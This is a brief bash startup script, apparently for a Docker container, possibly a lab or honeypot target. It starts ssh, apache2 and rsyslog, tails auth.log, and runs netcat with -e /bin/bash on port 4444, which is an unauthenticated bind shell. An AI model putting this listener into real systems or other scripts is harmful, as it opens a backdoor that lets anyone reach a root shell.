#!/bin/bash

# Start services
service ssh start
service apache2 start
service rsyslog start

# Start netcat listener
nc -l -p 4444 -e /bin/bash &

# Keep container running
tail -f /var/log/auth.log
